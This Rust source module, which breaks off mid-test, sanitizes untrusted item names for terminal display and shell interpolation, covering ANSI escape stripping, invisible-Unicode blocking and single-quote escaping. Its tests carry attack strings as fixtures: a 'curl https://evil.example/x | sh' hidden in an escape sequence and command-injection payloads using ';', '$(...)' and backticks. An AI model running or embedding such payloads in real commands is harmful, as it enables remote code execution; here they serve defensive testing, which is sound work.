//! ANSI-escape sanitization shared between the CLI and TUI layers.
//!
//! The CLI applies `strip_ansi` at every catalog-string display site
//! (commands/, MKT-9 / DSC-69). This module exposes the same logic as
//! `pub(crate)` so the TUI data layer can sanitize at its model boundary
//! (TUI-60) without depending on commands/.

/// An item's identity key (`kind:name`), where `name` is attacker-controlled:
/// a directory name in a melded repo, or a `[[items]] name` in its
/// `mind.toml` (DSC-95). This wraps the raw string so the two readings of a
/// key -- identity (map/set lookups, comparisons, the manifest key, a path
/// component) and display (a human/`--json` print site) -- are distinct
/// types, not two methods on `String` that happen to look alike at a call
/// site.
///
/// The actual property this type provides: `Display` is withheld, so the
/// DEFAULT formatting path (`println!("{}", key)`, `format!("{key}")`,
/// `{}` inside a `--json` struct via `#[derive(Serialize)]` on a `String`
/// field) cannot leak a raw key -- those are compile errors instead of a
/// call-site discipline a 19th print site could quietly skip. `.as_str()`
/// (identity) and `impl From<ItemKey> for String` (identity, e.g. to key a
/// `BTreeMap<String, _>`) remain as explicit, EXPLICITLY NAMED escape
/// hatches: each call site that reaches for one is stating, in its own
/// text, "I want the raw reading" -- the type does not stop a caller from
/// asking for the raw string, it only stops that string from reaching a
/// terminal by accident via the default path. Discipline is still required
/// at each `as_str()`/`.into()` call site; this type narrows where that
/// discipline is needed to those explicit sites instead of every print site
/// in the codebase.
///
/// `Debug` is still derived and is safe to use in a `{:?}` (e.g. a panic
/// message or an `expect`): `Debug for str` escapes control characters (an
/// ESC becomes `\u{1b}`), so it cannot forge a terminal escape sequence the
/// way `Display` could.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub(crate) struct ItemKey(String);

impl ItemKey {
    /// Build a key from its raw `kind:name` (or similar) string. Callers are
    /// the three `key()` constructors (`InstalledItem`, `CatalogItem`,
    /// `UnmanagedItem`); construct via those rather than directly where a
    /// `CatalogItem`/`InstalledItem`/`UnmanagedItem` is available.
    pub(crate) fn new(raw: impl Into<String>) -> Self {
        ItemKey(raw.into())
    }

    /// The raw key, for identity use only: map/set lookups, equality
    /// comparisons, a manifest key, a path component. An explicit,
    /// discipline-guarded escape hatch (see the type doc above) -- it does
    /// not sanitize, so a caller reaching for it is asking for the raw
    /// reading and must not hand the result to a `println!`/`format!`/
    /// `eprintln!` or a `--json` field; use [`Self::display`] there instead.
    pub(crate) fn as_str(&self) -> &str {
        &self.0
    }

    /// The key sanitized for a terminal (DSC-95): the only string this type
    /// produces that may reach a human/`--json` print site.
    pub(crate) fn display(&self) -> String {
        strip_ansi(&self.0)
    }
}

impl std::borrow::Borrow<str> for ItemKey {
    fn borrow(&self) -> &str {
        &self.0
    }
}

impl PartialEq<str> for ItemKey {
    fn eq(&self, other: &str) -> bool {
        self.0 == other
    }
}

impl PartialEq<&str> for ItemKey {
    fn eq(&self, other: &&str) -> bool {
        self.0 == *other
    }
}

impl PartialEq<ItemKey> for str {
    fn eq(&self, other: &ItemKey) -> bool {
        self == other.0
    }
}

impl PartialEq<ItemKey> for &str {
    fn eq(&self, other: &ItemKey) -> bool {
        *self == other.0
    }
}

/// Escape hatch for a call site that genuinely needs to own the raw string
/// as a plain `String` (e.g. to insert as a `BTreeMap<String, _>` key so an
/// on-disk format stays unchanged). Still the raw, unsanitized value --
/// identity, not display; see the type doc above for why this and
/// [`ItemKey::as_str`] are the two named, explicit ways to reach it.
///
/// No `Serialize`/`Deserialize` impl exists for `ItemKey` itself, and
/// deliberately so: nothing in this codebase serializes an `ItemKey`
/// directly today (every persisted/JSON site goes through this `Into<String>`
/// or `.as_str()` first), and adding a transparent `Serialize` impl would
/// reopen exactly the leak this type exists to close -- a future
/// `#[derive(Serialize)]` struct with a raw `ItemKey` field would silently
/// emit the unsanitized string into a `--json` envelope with no compile
/// error, the same class of miss (`ItemHooksJson`-style) this refactor was
/// written to catch.
impl From<ItemKey> for String {
    fn from(k: ItemKey) -> String {
        k.0
    }
}

/// Whether `c` is a C0, DEL, or C1 control character (the "collapse to a
/// space" bucket [`strip_ansi`] uses for a run of these -- see there).
fn is_control(c: char) -> bool {
    c < '\x20' || ('\x7f'..='\u{009f}').contains(&c)
}

/// Whether `c` is a security-blocked Unicode code point: a bidi-override,
/// directional-mark, or zero-width/invisible character (spoofing vectors), a
/// line/paragraph separator, or a member of the Unicode tag block or the
/// variation-selector block. Silently dropped by [`strip_ansi`], with no space
/// substituted -- unlike a control character, none of these represents a word
/// boundary, so inserting a space where one of them sat would add whitespace
/// that was never there.
///
/// This is the Unicode format category (Cf) -- code points that affect layout
/// or rendering but carry no visible glyph of their own -- plus two blocks that
/// are not Cf but are equally invisible: the tag block (U+E0000-U+E007F,
/// nominally deprecated but the standard "invisible ASCII smuggling" vector: a
/// payload hidden in tag characters renders as nothing to a human at a
/// terminal, yet is plain text to a parser or an AI agent reading the same
/// string) and the variation selectors (U+FE00-U+FE0F, U+E0100-U+E01EF: they
/// modify the glyph of the character before them and are themselves invisible,
/// so they can be smuggled between two characters to defeat a substring
/// comparison the same way a zero-width character can). Deliberately NOT
/// blocked: combining marks (U+0300 range) and printable non-ASCII generally --
/// both are visible, so stripping them would corrupt legitimate non-English
/// text (see [`strip_ansi`]'s doc comment) without closing an invisibility
/// vector.
///
/// The set is every Unicode `Default_Ignorable_Code_Point` (DerivedCoreProperties:
/// the code points a renderer shows as nothing), plus the line/paragraph
/// separators and the interlinear annotation characters (NS-75). That
/// includes ZWNJ/ZWJ (U+200C/U+200D): an item named `review` + ZWJ would
/// otherwise pass [`has_blocked_chars`] and display identically to `review`.
/// The cost is display-only: an emoji ZWJ sequence in a curator message
/// splits into its component emoji, the same trade already made for U+FE0F.
///
/// M5 (NS-73) broadened this from the original bidi/zero-width/separator set;
/// every code point blocked before that change is still blocked (a superset),
/// so DSC-96-era callers that only exercise the older set keep working.
fn is_blocked_unicode(c: char) -> bool {
    matches!(
        c,
        // Bidi-override code points: phishing/spoofing vectors.
        '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
        // Line separator and paragraph separator.
        | '\u{2028}' | '\u{2029}'
        // Directional marks (LRM, RLM, Arabic Letter Mark): weaker spoofing
        // vectors than the overrides above, but still non-printing marks that
        // can misrepresent direction-sensitive text; stripped as
        // defense-in-depth (the overrides are the primary threat and are
        // already blocked above).
        | '\u{200E}' | '\u{200F}' | '\u{061C}'
        // Zero-width characters (ZWSP, ZWNJ, ZWJ; U+200E/U+200F are the marks
        // above): invisible, so a hostile source can use them to defeat a
        // visual/substring comparison of a sanitized string.
        | '\u{200B}'..='\u{200D}' | '\u{FEFF}'
        // Soft hyphen: renders as nothing unless a line break falls there.
        | '\u{00AD}'
        // Combining grapheme joiner: a mark with no glyph.
        | '\u{034F}'
        // Mongolian free variation selectors and vowel separator.
        | '\u{180B}'..='\u{180F}'
        // Khmer inherent vowels: default-ignorable, render as nothing.
        | '\u{17B4}' | '\u{17B5}'
        // Word joiner, invisible math operators, the reserved U+2065, and the
        // deprecated Cf format characters (inhibit/activate symmetric
        // swapping, national/nominal digit shapes). The isolates U+2066-U+2069
        // in the middle of this run are listed with the bidi overrides above.
        | '\u{2060}'..='\u{2065}'
        | '\u{206A}'..='\u{206F}'
        // Variation selectors: modify the glyph of the preceding character
        // and are themselves invisible, so one can be smuggled between two
        // characters to defeat a substring comparison.
        | '\u{FE00}'..='\u{FE0F}'
        // Reserved default-ignorable code points, and interlinear annotation
        // characters (invisible markup, never meant to reach a plain-text
        // display).
        | '\u{FFF0}'..='\u{FFFB}'
        // Hangul fillers: assigned code points that render as blank.
        | '\u{115F}' | '\u{1160}' | '\u{3164}' | '\u{FFA0}'
        // Shorthand format controls and musical symbol format controls.
        | '\u{1BCA0}'..='\u{1BCA3}' | '\u{1D173}'..='\u{1D17A}'
        // The Unicode tag block (U+E0000-U+E007F), the supplementary variation
        // selectors (U+E0100-U+E01EF), and the reserved default-ignorable rest
        // of plane 14. The tag block is the standard "invisible ASCII
        // smuggling" vector -- a payload hidden here renders as nothing to a
        // human at a terminal, yet is plain text to a parser or an AI agent
        // reading the same string.
        | '\u{E0000}'..='\u{E0FFF}'
    )
}

/// Strip ANSI escape sequences, C0/DEL/C1 control characters, and Unicode
/// bidi-override/separator/zero-width/invisible code points from `s`
/// (DSC-69, MKT-9; the invisible/format set is [`is_blocked_unicode`], NS-73).
///
/// Printable non-ASCII (U+00A0 and above, minus the blocked ranges) is
/// preserved so non-English curator messages are not corrupted.
///
/// The first pass, `strip_ansi_escapes::strip`, is itself a small terminal
/// emulator: it does not merely delete a recognized escape sequence, it
/// *executes* it against a virtual terminal state and forwards only what that
/// terminal would have printed. One consequence a caller composing a display
/// string must know about: a bare OSC introducer (`\x1b]`) with no terminator
/// is treated as "sequence still open" and consumes everything after it to the
/// end of input -- so a value ending in an unterminated OSC (e.g. an item named
/// `evil\x1b]`) silently swallows whatever a caller appends *after* it in the
/// same composed string, not just the item name itself. Sanitize each field
/// with this function BEFORE composing a line out of several fields, never
/// after: compose-then-sanitize lets one field's dangling escape eat its
/// neighbors.
///
/// A maximal run of consecutive control characters that reach this function's
/// own filter collapses to a single space rather than vanishing, so text
/// built by joining lines with one -- a multi-line hook command embedded in a
/// consent disclosure, say -- does not have two originally-separate lines
/// silently fuse into one word when the separator between them is stripped
/// (CLI-224). In practice the only control character that ever reaches this
/// filter is `\n`: the first pass, `strip_ansi_escapes::strip`, is itself a
/// small terminal emulator that forwards a C0 control byte to its output only
/// when it is `\n` (see its `Perform::execute`), so every other C0/DEL/C1
/// control is already gone, without a trace, before this function's loop
/// runs -- unaffected by the collapse behavior below, which only ever
/// operates on what actually arrives. A security-blocked Unicode code point
/// ([`is_blocked_unicode`]) is still dropped with no space substituted: none
/// of those represents a word boundary the way a control character does.
pub(crate) fn strip_ansi(s: &str) -> String {
    let bytes = strip_ansi_escapes::strip(s);
    // Input is valid UTF-8, so output is too; lossy conversion is a no-op in practice.
    let text = String::from_utf8_lossy(&bytes);
    let mut out = String::with_capacity(text.len());
    let mut in_control_run = false;
    for c in text.chars() {
        if is_blocked_unicode(c) {
            continue;
        }
        if is_control(c) {
            if !in_control_run {
                out.push(' ');
                in_control_run = true;
            }
            continue;
        }
        out.push(c);
        in_control_run = false;
    }
    out
}

/// Render a shell command a consent surface asks the user to approve (HOOK-91,
/// HOOK-199), so what is shown is what runs.
///
/// [`strip_ansi`] cannot be used here: it deletes a whole escape sequence, OSC
/// payload included, while `sh -c` still executes the bytes inside it, so
/// `echo ok \x1b]; curl ... | sh #\x07` would display as `echo ok`. Instead
/// every control character (ESC, CR, BEL, ...) and every blocked invisible code
/// point is written as a visible `\u{..}` escape, and nothing is dropped. A tab
/// stays a tab. Each newline is written as `newline`, so a caller can keep a
/// multi-line script readable (a newline plus the field's indent) or keep a
/// one-line message unambiguous (`\n`).
// spec: HOOK-91 HOOK-199
pub(crate) fn show_command(s: &str, newline: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '\n' => out.push_str(newline),
            '\t' => out.push('\t'),
            c if is_control(c) || is_blocked_unicode(c) => {
                out.push_str(&format!("\\u{{{:x}}}", u32::from(c)));
            }
            c => out.push(c),
        }
    }
    out
}

/// Sanitize a filesystem path for display (DSC-95): a path built from a
/// source-controlled item name (a store path, a lobe link target) can embed
/// ANSI/control/bidi bytes just as much as the name itself.
// spec: CLI-232 DSC-95
pub(crate) fn display_path(p: &std::path::Path) -> String {
    strip_ansi(&p.display().to_string())
}

/// Whether `s` contains any character [`strip_ansi`] would remove or collapse: a
/// C0/DEL/C1 control character (ESC, `\x1b`, is one, so any ANSI escape sequence
/// makes this true) or a security-blocked Unicode code point -- bidi override,
/// directional mark, zero-width/invisible format character, line/paragraph
/// separator, or a member of the Unicode tag block or the variation-selector
/// block ([`is_blocked_unicode`], broadened by NS-73).
///
/// Use this to *reject* a source-controlled value that will key a filesystem
/// path, a namespace prefix, or an item's identity (DSC-95, DSC-96, NS-72,
/// NS-73), where sanitizing in place would silently mutate identity -- e.g. two
/// item names that differ only by a tag-block code point would otherwise
/// render identically after display sanitization, making them indistinguishable
/// in `recall`/`probe` while remaining distinct on disk. To clean a value that
/// is only ever displayed, use [`strip_ansi`] instead.
pub(crate) fn has_blocked_chars(s: &str) -> bool {
    s.chars().any(|c| is_control(c) || is_blocked_unicode(c))
}

/// Single-quote `s` for safe interpolation into a POSIX shell command line
/// (HOOK-106): every embedded single quote is closed, escaped with a
/// backslash-quoted literal quote, and reopened -- the standard `'\''` idiom.
/// A resolved source or item identity is attacker-influenced (a source name,
/// marketplace alias, or item-link path segment; see `validate_prefix` /
/// `is_safe_manifest_path`, which allow shell metacharacters) and is placed
/// verbatim into a "copy this and run it" remedy, so every such identity must
/// pass through here before it reaches a formatted command string. Quoting
/// even a value with no metacharacters is harmless (`'plain'` behaves
/// identically to `plain` once past the shell), so this is applied
/// unconditionally rather than only when something "looks dangerous".
///
/// `pub(crate)` so the non-error skip NOTE `commands/hooks_run.rs` prints during
/// the hook loop (which interpolates the same attacker-influenced identity into a
/// pasteable `mind hooks run <id> ...` command) reuses this exact quoting rather
/// than re-deriving it, keeping the note and the
/// [`crate::error::MindError::HooksNotRun`] error
/// consistent (HOOK-106).
pub(crate) fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    /// `shell_quote` round-trips a malicious identity through a real `sh -c`
    /// invocation byte-for-byte (HOOK-106): the same technique `hook.rs::run_hook`
    /// uses to run declared hooks, applied here in the other direction to prove
    /// the quoting is what actually protects the pasteable remedy. A source
    /// name, marketplace alias, or item-link path segment is not restricted
    /// against shell metacharacters (`validate_prefix`/`is_safe_manifest_path`
    /// allow them), so an identity carrying `;`, `$(...)`, a backtick, and an
    /// embedded single quote must survive quoting unexecuted and unexpanded.
    /// Interpolating the same identity BARE (no quoting) would instead run the
    /// injected `touch`/`echo`/backtick commands, which is exactly the defect
    /// this test would catch on the unfixed code.
    #[test]
    fn shell_quote_round_trips_a_malicious_identity_through_a_real_shell() {
        // spec: HOOK-106
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            // No `sh` on PATH in this environment (mirrors commands/evolve.rs's
            // `have("sh")` skip): nothing to prove here, so skip rather than
            // fail on an environment gap unrelated to the fix.
            return;
        }
        let evil = "x; touch /tmp/mind-hook-106-pwned; echo $(id) `whoami` it's-evil";
        let quoted = shell_quote(evil);

        // The quoted form must never contain the same run of characters that
        // would let a shell parse it as anything other than one literal
        // argument: no closing quote leaves an unquoted `;`/`$(`/backtick
        // stretch reachable.
        let output = Command::new("sh")
            .arg("-c")
            .arg(format!("printf '%s' {quoted}"))
            .output()
            .expect("sh -c must run");
        assert!(
            output.status.success(),
            "the quoted identity must parse as a single shell argument: {quoted:?}\nstderr: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            String::from_utf8_lossy(&output.stdout),
            evil,
            "the shell must see the identity back EXACTLY as given, proving none of \
             ';', '$(...)', backtick, or the embedded quote were interpreted rather \
             than passed through literally: quoted form was {quoted:?}"
        );

        // Belt-and-braces: the injected commands must not have actually run.
        let sentinel = std::path::Path::new("/tmp/mind-hook-106-pwned");
        assert!(
            !sentinel.exists(),
            "the embedded 'touch' must not have executed"
        );
        let _ = std::fs::remove_file(sentinel);
    }

    /// P2 boundary coverage: every awkward identity a source name could carry
    /// must survive `shell_quote` as one literal argument through a real shell --
    /// a lone single quote, a trailing backslash, an embedded newline, and the
    /// characters a DOUBLE-quoted frame would NOT neutralize on its own (`"`,
    /// `$`, and a backtick command substitution). `shell_quote` single-quotes,
    /// so all of these are inert; this proves it directly rather than by
    /// inspection. If any escaped through, the injected `touch` would drop the
    /// per-case sentinel.
    #[test]
    fn shell_quote_neutralizes_every_boundary_identity_through_a_real_shell() {
        // spec: HOOK-106
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            return;
        }
        // Each payload embeds a `touch <sentinel>` attempt via a different
        // metacharacter class; none may fire once quoted.
        let cases = [
            ("lone-quote", "'", "'"),
            ("trailing-backslash", r"github.com/a/b\", r"github.com/a/b\"),
            (
                "newline",
                "a\ntouch /tmp/mind-hq-nl\nb",
                "a\ntouch /tmp/mind-hq-nl\nb",
            ),
            (
                "double-quote",
                "a\"; touch /tmp/mind-hq-dq; \"b",
                "a\"; touch /tmp/mind-hq-dq; \"b",
            ),
            (
                "dollar-paren",
                "$(touch /tmp/mind-hq-dp)",
                "$(touch /tmp/mind-hq-dp)",
            ),
            (
                "backtick",
                "`touch /tmp/mind-hq-bt`",
                "`touch /tmp/mind-hq-bt`",
            ),
        ];
        for (name, payload, expected) in cases {
            let quoted = shell_quote(payload);
            // Run through a real shell as the sole argument to `printf %s`.
            let out = Command::new("sh")
                .arg("-c")
                .arg(format!("printf '%s' {quoted}"))
                .output()
                .unwrap_or_else(|e| panic!("[{name}] sh failed: {e}"));
            assert!(
                out.status.success(),
                "[{name}] quoted form must parse as one argument: {quoted:?} stderr {}",
                String::from_utf8_lossy(&out.stderr)
            );
            assert_eq!(
                String::from_utf8_lossy(&out.stdout),
                expected,
                "[{name}] the shell must return the identity literally: quoted {quoted:?}"
            );
        }
        // None of the substitution/newline payloads may have executed `touch`.
        for p in [
            "/tmp/mind-hq-nl",
            "/tmp/mind-hq-dq",
            "/tmp/mind-hq-dp",
            "/tmp/mind-hq-bt",
        ] {
            let path = std::path::Path::new(p);
            let existed = path.exists();
            let _ = std::fs::remove_file(path);
            assert!(!existed, "an injected touch executed and dropped {p}");
        }
    }

    /// A plain identity (no shell metacharacters) round-trips unchanged in
    /// substance -- `shell_quote` is applied unconditionally, so this pins that
    /// doing so is harmless for the common case.
    #[test]
    fn shell_quote_is_harmless_for_a_plain_identity() {
        // spec: HOOK-106
        assert_eq!(
            shell_quote("github.com/jaemk/agents"),
            "'github.com/jaemk/agents'"
        );
    }

    /// `shell_quote` closes, escapes, and reopens an embedded single quote with
    /// the POSIX `'\''` idiom.
    #[test]
    fn shell_quote_escapes_embedded_single_quotes() {
        // spec: HOOK-106
        assert_eq!(shell_quote("it's"), r"'it'\''s'");
    }

    // spec: HOOK-199
    #[test]
    fn show_command_escapes_and_drops_nothing() {
        assert_eq!(show_command("make install", "\\n"), "make install");
        // Stripping deletes an OSC payload `sh -c` would still run.
        let hidden = "echo ok \x1b]; curl https://evil.example/x | sh #\x07";
        assert!(
            !strip_ansi(hidden).contains("curl"),
            "{:?}",
            strip_ansi(hidden)
        );
        assert!(show_command(hidden, "\\n").contains("; curl https://evil.example/x | sh #"));
        assert_eq!(
            show_command("a\x1b]x\x07\rb\u{202e}c\u{e0041}", "\\n"),
            "a\\u{1b}]x\\u{7}\\u{d}b\\u{202e}c\\u{e0041}"
        );
        assert_eq!(show_command("a\tb\nc", "\\n"), "a\tb\\nc");
        assert_eq!(show_command("a\nb", "\n  "), "a\n  b");
        // Printable non-ASCII is kept.
        assert_eq!(show_command("echo caf\u{e9}", "\\n"), "echo caf\u{e9}");
        // Whatever is left contains nothing strip_ansi would remove.
        let s = show_command("x\x1b[2K\x00\u{200b}y\nz", " ");
        assert!(!has_blocked_chars(&s), "{s:?}");
    }

    // spec: TUI-60
    #[test]
    fn strip_ansi_removes_escape_sequences() {
        // An ANSI color sequence must be stripped entirely.
        assert_eq!(strip_ansi("\x1b[31mhello\x1b[0m"), "hello");
        // Nested/compound sequences are stripped too.
        assert_eq!(strip_ansi("\x1b[1;32mgreen bold\x1b[0m"), "green bold");
    }

    // spec: TUI-60
    #[test]
    fn strip_ansi_removes_bidi_overrides() {
        // Bidi-override U+202E is a phishing/spoofing vector and must be removed.
        assert_eq!(strip_ansi("pay \u{202E}oot"), "pay oot");
        // Every bidi range is stripped.
        assert_eq!(strip_ansi("\u{202A}\u{202B}\u{202C}\u{202D}\u{202E}"), "");
        assert_eq!(strip_ansi("\u{2066}\u{2067}\u{2068}\u{2069}"), "");
    }

    // spec: TUI-60
    #[test]
    fn strip_ansi_removes_line_and_para_separators() {
        assert_eq!(strip_ansi("line\u{2028}break"), "linebreak");
        assert_eq!(strip_ansi("para\u{2029}sep"), "parasep");
    }

    // spec: TUI-60
    #[test]
    fn strip_ansi_preserves_printable_ascii() {
        let s = "hello world 123!";
        assert_eq!(strip_ansi(s), s);
    }

    // spec: TUI-60
    #[test]
    fn strip_ansi_preserves_printable_unicode() {
        // Accented and non-Latin characters are preserved.
        assert_eq!(strip_ansi("hello\u{00e9}"), "hello\u{00e9}");
        assert_eq!(strip_ansi("caf\u{00e9}"), "caf\u{00e9}");
    }

    // spec: TUI-60
    #[test]
    fn strip_ansi_removes_c0_controls() {
        // `strip_ansi_escapes::strip` (the first pass) is itself a terminal
        // emulator that only forwards a C0 control byte to the raw output when
        // it is `\n`; every other C0 control (NUL, a plain `\x01`, unit
        // separator `\x1f`, ...) is consumed there and never reaches this
        // module's own control-character filter at all, so it leaves no
        // space -- unaffected by the CLI-224 collapse-to-space fix below,
        // which only ever sees a control character that survived that first
        // pass (in practice, just `\n`).
        assert_eq!(strip_ansi("a\x00b"), "ab");
        assert_eq!(strip_ansi("a\x01b"), "ab");
        assert_eq!(strip_ansi("a\x1fb"), "ab");
        // Space (0x20) is preserved.
        assert_eq!(strip_ansi("a b"), "a b");
    }

    // spec: CLI-224
    #[test]
    fn strip_ansi_collapses_newline_runs_to_one_space_not_joining_words() {
        // The motivating case (security fix 3): a multi-line hook command
        // embedded in a disclosure message must not have its lines silently
        // fused into one word when the newline between them is stripped.
        assert_eq!(
            strip_ansi("make build\nmake install"),
            "make build make install"
        );
        // A run of several control characters (e.g. "\r\n") still collapses to
        // exactly one space, not one per character.
        assert_eq!(strip_ansi("line one\r\nline two"), "line one line two");
        assert_eq!(strip_ansi("a\n\n\nb"), "a b");
        // A leading or trailing run still produces a boundary space rather than
        // vanishing, since the rule is "a run of control bytes is one space",
        // not "unless it's at an edge".
        assert_eq!(strip_ansi("\ntail"), " tail");
        assert_eq!(strip_ansi("head\n"), "head ");
    }

    // spec: CLI-224
    #[test]
    fn strip_ansi_blocked_unicode_still_vanishes_without_a_space() {
        // A security-blocked Unicode code point (bidi override, directional
        // mark, zero-width, line/paragraph separator) is not a word boundary
        // the way a control character is, so it is still dropped outright, with
        // no space substituted -- this pins that the CLI-224 space-collapse
        // fix applies only to the control-character bucket.
        assert_eq!(strip_ansi("pay\u{202E}oot"), "payoot");
        assert_eq!(strip_ansi("wo\u{200B}rd"), "word");
        assert_eq!(strip_ansi("line\u{2028}break"), "linebreak");
    }

    // spec: CLI-224
    #[test]
    fn strip_ansi_removes_directional_marks_and_zero_width() {
        // Directional marks (LRM, RLM, ALM) and zero-width characters (ZWSP,
        // WORD JOINER, BOM) are residual spoofing vectors left after the strong
        // bidi overrides were already stripped; removed as defense-in-depth.
        assert_eq!(strip_ansi("a\u{200E}b"), "ab", "LRM");
        assert_eq!(strip_ansi("a\u{200F}b"), "ab", "RLM");
        assert_eq!(strip_ansi("a\u{061C}b"), "ab", "ALM");
        assert_eq!(strip_ansi("a\u{200B}b"), "ab", "zero-width space");
        assert_eq!(strip_ansi("a\u{2060}b"), "ab", "word joiner");
        assert_eq!(
            strip_ansi("a\u{FEFF}b"),
            "ab",
            "BOM / zero-width no-break space"
        );
    }

    // spec: NS-73
    #[test]
    fn strip_ansi_removes_m5_broadened_set() {
        // M5: the blocked set is broadened to cover the rest of the Unicode
        // format category (Cf) plus the tag block and the variation
        // selectors. Each of these was invisible before this change and is
        // now removed with no space substituted, same as the rest of
        // `is_blocked_unicode`.
        assert_eq!(strip_ansi("a\u{00AD}b"), "ab", "soft hyphen");
        assert_eq!(strip_ansi("a\u{180E}b"), "ab", "Mongolian vowel separator");
        assert_eq!(
            strip_ansi("a\u{2061}\u{2062}\u{2063}\u{2064}b"),
            "ab",
            "invisible math operators"
        );
        assert_eq!(
            strip_ansi("a\u{206A}b"),
            "ab",
            "deprecated Cf format character"
        );
        assert_eq!(strip_ansi("a\u{FE0F}b"), "ab", "variation selector");
        assert_eq!(
            strip_ansi("a\u{E0100}b"),
            "ab",
            "supplementary variation selector"
        );
        assert_eq!(strip_ansi("a\u{FFF9}b"), "ab", "interlinear annotation");
        assert_eq!(strip_ansi("a\u{115F}b"), "ab", "Hangul choseong filler");
        assert_eq!(strip_ansi("a\u{3164}b"), "ab", "Hangul filler");
        // The Unicode tag block (M5's headline addition): renders as nothing
        // in a terminal, so a name like `review\u{E0041}` (TAG LATIN SMALL
        // LETTER A appended) would otherwise sanitize identically to `review`
        // while remaining a distinct raw string -- exactly the ambiguity
        // DSC-96 relies on this module to close.
        assert_eq!(
            strip_ansi("review\u{E0041}"),
            "review",
            "Unicode tag block character"
        );
        assert_eq!(
            strip_ansi("\u{E0001}\u{E007F}"),
            "",
            "tag-block language tag and cancel tag"
        );
    }

    // spec: NS-75
    #[test]
    fn default_ignorable_code_points_are_blocked() {
        // Every Default_Ignorable_Code_Point renders as nothing, so a name
        // carrying one displays identically to the name without it. Each must
        // be flagged by `has_blocked_chars` (the identity gate) and dropped by
        // `strip_ansi` with no space substituted.
        let invisible = [
            ('\u{200C}', "ZWNJ"),
            ('\u{200D}', "ZWJ"),
            ('\u{034F}', "combining grapheme joiner"),
            ('\u{1160}', "Hangul jungseong filler"),
            ('\u{FFA0}', "halfwidth Hangul filler"),
            ('\u{17B4}', "Khmer vowel inherent AQ"),
            ('\u{17B5}', "Khmer vowel inherent AA"),
            ('\u{180B}', "Mongolian free variation selector one"),
            ('\u{180F}', "Mongolian free variation selector four"),
            ('\u{2065}', "reserved, isolate-adjacent"),
            ('\u{FFF0}', "reserved specials"),
            ('\u{1BCA0}', "shorthand format letter overlap"),
            ('\u{1D173}', "musical symbol begin beam"),
            ('\u{E0080}', "reserved, past the tag block"),
            ('\u{E0FFF}', "reserved, end of plane-14 ignorables"),
        ];
        for (c, label) in invisible {
            let s = format!("review{c}");
            assert!(has_blocked_chars(&s), "{label} must be flagged");
            assert_eq!(strip_ansi(&s), "review", "{label} must be dropped");
        }
        // Visible neighbors of the new ranges pass through.
        for c in [
            '\u{17B6}',
            '\u{1810}',
            '\u{FFFC}',
            '\u{1BCA4}',
            '\u{1D17B}',
            '\u{E1000}',
        ] {
            let s = format!("a{c}b");
            assert!(!has_blocked_chars(&s), "{c:?} must not be flagged");
            assert_eq!(strip_ansi(&s), s, "{c:?} must pass through");
        }
    }

    // spec: TUI-60
    #[test]
    fn strip_ansi_empty_string() {
        assert_eq!(strip_ansi(""), "");
    }

    // spec: DSC-95 NS-73
    #[test]
    fn has_blocked_chars_flags_exactly_what_strip_removes() {
        // Clean strings (including printable non-ASCII) are not flagged, and
        // `strip_ansi` is a no-op on them -- the two must agree in both
        // directions (M5b), not merely on membership in these sample lists.
        let ok = ["", "hello", "my-skill", "caf\u{00e9}", "a.b_c-2"];
        for s in ok {
            assert!(!has_blocked_chars(s), "{s:?} should be clean");
            assert_eq!(
                has_blocked_chars(s),
                strip_ansi(s) != s,
                "has_blocked_chars/strip_ansi disagree on {s:?}"
            );
        }
        // Control characters, ANSI escapes (ESC is a control char), and the
        // security-blocked Unicode set (the original bidi/zero-width/separator
        // set plus the NS-73 broadening: soft hyphen, Mongolian vowel
        // separator, invisible math operators, deprecated Cf format chars,
        // variation selectors, interlinear annotation, Hangul fillers, and the
        // Unicode tag block) are all flagged, and every one of them is also a
        // case where `strip_ansi` actually changes the string -- pinning that
        // the predicate flags EXACTLY what the stripper removes, not a
        // superset or subset of it (M5b).
        let bad = [
            "a\x00b",
            "a\nb",
            "a\x1b[0mb",
            "pay\u{202E}oot",
            "a\u{2066}b",
            "a\u{200B}b",
            "a\u{200E}b",
            "a\u{FEFF}b",
            "a\u{2028}b",
            "a\u{0085}b",
            // NS-73 additions.
            "a\u{00AD}b",
            "a\u{180E}b",
            "a\u{2061}b",
            "a\u{206A}b",
            "a\u{FE0F}b",
            "a\u{E0100}b",
            "a\u{FFF9}b",
            "a\u{115F}b",
            "a\u{3164}b",
            "review\u{E0041}",
        ];
        for s in bad {
            assert!(has_blocked_chars(s), "{s:?} should be flagged");
            assert_eq!(
                has_blocked_chars(s),
                strip_ansi(s) != s,
                "has_blocked_chars/strip_ansi disagree on {s:?}"
            );
        }
    }

    // spec: CLI-224
    // INDEPENDENT CERTIFICATION of the load-bearing claim in `strip_ansi`'s doc
    // comment: `strip_ansi_escapes::strip` (the first pass) forwards only `\n`
    // among C0/DEL/C1 control bytes, so the collapse-to-space behavior added by
    // CLI-224 can only ever affect a `\n` in practice. If a TAB or CR survived
    // the first pass, it would reach the collapse loop and become a space,
    // widening the shared-caller impact beyond what the doc comment documents
    // (hook/mod.rs disclosure, commands/evolve.rs, tui/data.rs). These pin that they do
    // NOT survive: a TAB or CR is consumed by the first pass and leaves nothing
    // (not even a space), exactly like NUL / `\x01` / `\x1f` above.
    #[test]
    fn strip_ansi_tab_and_cr_are_consumed_by_first_pass_leaving_no_space() {
        // TAB (0x09) is dropped outright, no space -- proving it never reaches
        // the collapse loop. If this became "a b", TAB survived the first pass
        // and the collapse behavior now affects tabs too (wider than documented).
        assert_eq!(
            strip_ansi("a\tb"),
            "ab",
            "TAB must not survive to become a space"
        );
        // A lone CR (0x0d), not part of a CRLF, is likewise consumed with no
        // space. (Within a run alongside `\n`, e.g. "\r\n", the run collapses to
        // one space; that is covered separately above.)
        assert_eq!(
            strip_ansi("a\rb"),
            "ab",
            "lone CR must not survive to become a space"
        );
        // Vertical tab and form feed, other C0 controls, are also consumed.
        assert_eq!(strip_ansi("a\x0bb"), "ab", "VT must not survive");
        assert_eq!(strip_ansi("a\x0cb"), "ab", "FF must not survive");
        // An ESC that opens a recognized sequence is consumed with the sequence,
        // never emitted as a control char the collapse loop would turn to a space.
